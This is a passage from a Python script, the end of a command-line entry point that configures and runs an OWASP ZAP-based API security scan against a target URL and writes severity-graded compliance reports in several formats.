    parser.add_argument("--openapi-spec", help="OpenAPI specification URL")
    parser.add_argument("--swagger-spec", help="Swagger specification URL")
    parser.add_argument("--auth-method", choices=["basic", "oauth2", "jwt"],
                       help="Authentication method")
    parser.add_argument("--auth-config", help="Authentication configuration file")
    parser.add_argument("--compliance", nargs="+",
                       choices=["OWASP_TOP10", "PCI_DSS", "GDPR", "SOX"],
                       help="Compliance frameworks to test")
    parser.add_argument("--output", help="Output directory for reports")
    parser.add_argument("--formats", nargs="+",
                       choices=["json", "html", "sarif", "pdf"],
                       default=["json", "html"],
                       help="Report output formats")
    parser.add_argument("--verbose", "-v", action="store_true",
                       help="Enable verbose logging")

    args = parser.parse_args()

    # Setup logging
    log_level = logging.DEBUG if args.verbose else logging.INFO
    logging.basicConfig(
        level=log_level,
        format='%(asctime)s - %(name)s - %(levelname)s - %(message)s'
    )

    # Create configuration
    config = EnterpriseZAPConfig(
        zap_path=args.zap_path,
        api_key=args.api_key,
        compliance_frameworks=args.compliance or ["OWASP_TOP10"],
        report_formats=args.formats
    )

    # Create API security profile
    profile = APISecurityProfile(
        name=args.profile,
        description=f"Security testing profile: {args.profile}",
        openapi_spec_url=args.openapi_spec,
        swagger_spec_url=args.swagger_spec
    )

    # Load authentication configuration
    auth_config = None
    if args.auth_config and Path(args.auth_config).exists():
        with open(args.auth_config, 'r') as f:
            auth_config = json.load(f)

    # Initialize and run scanner
    scanner = EnterpriseZAPAutomation(config)

    try:
        # Start ZAP
        if not await scanner.start_zap():
            print("Failed to start ZAP")
            exit(1)

        # Run scan
        results = await scanner.scan_target(args.target_url, profile, auth_config)

        # Generate reports
        reports = await scanner.generate_comprehensive_report(results, args.formats)

        # Save reports
        if args.output:
            output_dir = Path(args.output)
            output_dir.mkdir(exist_ok=True)

            for format_type, content in reports.items():
                output_file = output_dir / f"security_report.{format_type}"
                with open(output_file, 'w', encoding='utf-8') as f:
                    f.write(content)
                print(f"Report saved: {output_file}")
        else:
            print(reports.get("json", json.dumps(results, indent=2, default=str)))

        # Print summary
        if results["success"]:
            summary = results["summary"]
            print(f"\nScan Summary:")
            print(f"Total findings: {summary['total_findings']}")
            print(f"Critical: {summary['critical_findings']}")
            print(f"High: {summary['high_findings']}")
            print(f"Medium: {summary['medium_findings']}")
            print(f"Low: {summary['low_findings']}")

            risk_metrics = results["risk_metrics"]
            print(f"Overall Risk: {risk_metrics['risk_level']} ({risk_metrics['overall_risk_score']:.1f}/100)")
        else:
            print(f"Scan failed: {results.get('error', 'Unknown error')}")
            exit(1)

    finally:
        await scanner.stop_zap()


if __name__ == "__main__":
    asyncio.run(main())